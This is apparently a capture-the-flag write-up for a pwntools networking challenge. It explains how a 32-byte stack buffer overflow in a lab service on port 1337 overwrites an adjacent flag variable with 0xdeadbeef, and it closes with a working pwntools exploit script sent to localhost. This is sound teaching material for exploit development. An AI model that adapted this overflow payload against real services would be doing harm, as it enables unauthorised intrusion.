>Unpacking the code 

```
buzz@intro2pwn:~/IntroToPwntools/IntroToPwntools/networking$ ls -al
total 24
drwxrwxr-x 2 buzz   buzz   4096 Jun 10  2021 .
drwxrwxr-x 6 buzz   buzz   4096 May 19  2021 ..
-rw-rw-r-- 1 dizmas dizmas  194 May 19  2021 note_to_buzz.txt
-rwxrwxr-x 1 buzz   buzz   7700 May 19  2021 serve_test
-rw-rw-r-- 1 buzz   buzz   2400 May 19  2021 test_networking.c
buzz@intro2pwn:~/IntroToPwntools/IntroToPwntools/networking$ cat note_to_buzz.txt 
Dear buzz,

I'm running a service on port 1337, which has an overflow vulnerability.
I've left you a version that will run on port 1336 so that you can develop
your exploit. 

Sincerely,
dizmas
buzz@intro2pwn:~/IntroToPwntools/IntroToPwntools/networking$ 
```

The note tells us what port is serving our flag.

If you netcat that port, it was say "Give me deadbeef: " and prompt until the connection is closed (please note, each time the connection is closed, the service will close until the cron restarts it each minute). To test out exploit, we can run our own version on port 1336. We can use tmux or use a second ssh session to have two interfaces, one to run the service, and one to develop out exploit.

The code for this challenge is more involved that the previous challenges. I have used the following code, and edited it for my own purpose: [https://www.geeksforgeeks.org/tcp-server-client-implementation-in-c/](https://www.geeksforgeeks.org/tcp-server-client-implementation-in-c/). For this challenge, we do not need to concern ourselves with main(), but only the target_function(). The struct at the beginning of the function, called targets, has two variables: buff and printflag. The buff is a char array of size MAX (MAX was defined to 32), and the printflag is a volatile int. These variables will be right next to each other in the stack, so if we manage to overflow the buff variable, then we can edit the printflag. If you see further down in the code, if the printflag variable is equal to 0xdeadbeef (in hex) then it will send the flag.

![[Pasted image 20230217235928.png]]
and we got the flag.

```
from pwn import *

io = remote('127.0.0.1', 1337)

offset = 32
padding = "A" * offset
overwrite = p32(0xdeadbeef)
payload = padding + overwrite

io.sendline(payload)

io.interactive()
```